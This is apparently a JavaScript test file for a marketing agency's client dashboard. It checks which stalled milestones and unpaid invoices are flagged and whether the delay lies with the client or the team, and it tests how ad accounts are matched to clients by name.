// Needs action: only clients still with us, owners are team members, every item says who the delay is on.
{
  const S = L.mergeSettings({ launchDays: 14, stages: [["Onboarding form", "client"], ["Kickoff call", "us"], ["Foundation (niche, offer, avatar)", "us"], ["Ad & VSL shoot  (client records)", "client"], ["Funnel build & tech setup", "us"], ["Ads live", "us"], ["Optimisation (ongoing)", "us"]].map(([name, owner]) => ({ name, owner, days: 2 })) });
  S.users = L.ensureUsers([{ id: "USR-002", name: "Pawan Maduriya", shortName: "Pawan" }, { id: "USR-003", name: "Ritesh Maduriya", shortName: "Ritesh" }]);
  const ms = (cid, doneUpTo) => S.stages.map((st, i) => ({ id: cid + i, clientId: cid, order: i + 1, stage: st.name, owner: st.owner, assignee: st.owner === "client" ? "Client" : "Ritesh Maduriya", dueDate: /Optimisation/.test(st.name) ? "" : "2026-11-0" + (i + 1), doneDate: i < doneUpTo ? "2026-11-0" + (i + 1) : "" }));
  const db = {
    clients: [
      { id: "a", name: "Waiting On Client", startDate: "2026-11-01", manager: "Ritesh Maduriya", status: "active" },
      { id: "b", name: "Waiting On Us", startDate: "2026-11-01", manager: "Ritesh Maduriya", status: "active" },
      { id: "c", name: "Launched Already", startDate: "2026-11-01", manager: "Ritesh Maduriya", status: "active" },
      { id: "d", name: "Term Over", startDate: "2026-06-01", endDate: "2026-09-01", manager: "Ritesh Maduriya", status: "active" },
      { id: "e", name: "Gone", startDate: "2026-11-01", status: "churned" },
    ],
    milestones: [].concat(ms("a", 3), ms("b", 4), ms("c", 6), ms("d", 2), ms("e", 1)),
    payments: [{ id: "p1", clientId: "d", amount: 1000, paidAmount: 0, dueDate: "2026-12-01" }, { id: "p2", clientId: "a", amount: 1000, paidAmount: 0, dueDate: "2026-12-01" }],
    actions: [],
  };
  const items = L.commandItems(db, "2026-12-29", S);
  const ids = items.map((i) => i.id).sort();
  assert.deepEqual(ids, ["pay:p2", "stall:a", "stall:b"], "launched, term-ended and churned clients are left out");
  assert.equal(items.find((i) => i.id === "stall:a").delayBy, "client");
  assert.equal(items.find((i) => i.id === "stall:b").delayBy, "team");
  assert.equal(items.find((i) => i.id === "pay:p2").delayBy, "client");
  assert.ok(!items.some((i) => /unknown/.test(i.detail)));
  assert.equal(L.commandItems(db, "2026-12-29", S, { includeEnded: true }).filter((i) => i.clientId === "d").length >= 1, true, "client page still sees an ended client's items");
  assert.equal(L.teamUserFor("Ritesh", S.users).id, "USR-003"); assert.equal(L.teamUserFor("Ritesh Maduriya", S.users).id, "USR-003");
  assert.equal(L.teamUserFor("Aman", S.users), null); assert.equal(L.teamUserFor("Client", S.users), null);
  assert.equal(L.delaySide("Aman", S.users), "client"); assert.equal(L.delaySide("Pawan", S.users), "team");
  // The page must not define its own adsLiveDone: in the browser it would replace logic.js's and launched clients would show as stalled.
  assert.ok(!/function adsLiveDone\s*\(/.test(readFileSync(new URL("./src/app.js", import.meta.url), "utf8")), "app.js must not redefine adsLiveDone");
}

console.log("logic tests passed");

// Ad account suggestions: whole distinctive words, and only when client and account are each other's single best match.
{
  const acc = (id, name, biz) => ({ id, name, biz });
  const A = [acc("a_monk", "Sailor and Poet", "Sailor & Poet | Mindset"), acc("a_lead", "Leadership Coach", "Esha Dcosta"), acc("a_meera", "Meera's Ad Account (IOC)", "Getfitwithmeera"), acc("a_lip", "Dipa's Healing Center", ""), acc("a_own", "Vikas Paid Funnel", "Vikas 3X"), acc("a_karan", "HT Syndicate Ad Account", "Karan Bose")];
  const c = (id, name, business, adAccountId) => ({ id, name, business: business || "", adAccountId: adAccountId || "" });
  const pick = (cl, taken) => Object.fromEntries(Object.entries(L.suggestAccounts(cl, A, taken || {})).map(([k, a]) => [k, a.id]));
  assert.deepEqual(pick([c("1", "Sandra Iyer", "Pattern Lab"), c("2", "Poonam Randhawa"), c("3", "Harish Coach", "Harish Coaches"), c("4", "Chandra Raju", "Life Academy (name may change)")]), {});
  assert.deepEqual(pick([c("1", "Meera Joshi"), c("2", "Esha Dcosta"), c("3", "Dr Dipaa Shah"), c("4", "Karan Bose"), c("5", "Karan Mehta"), c("6", "Sonal Rao", "Sailor and Poet")]), { 1: "a_meera", 2: "a_lead", 3: "a_lip", 4: "a_karan", 6: "a_monk" });
  assert.deepEqual(pick([c("1", "Meera Joshi"), c("2", "Meera Rao")]), {}); // two clients fit: a person picks
  assert.deepEqual(pick([c("1", "Meera Joshi", "", "act_9"), c("2", "Meera Rao")]), {});
  assert.deepEqual(pick([c("1", "Meera Joshi")], { a_meera: ["Someone"] }), {});
}
console.log("ok ad account suggestions");
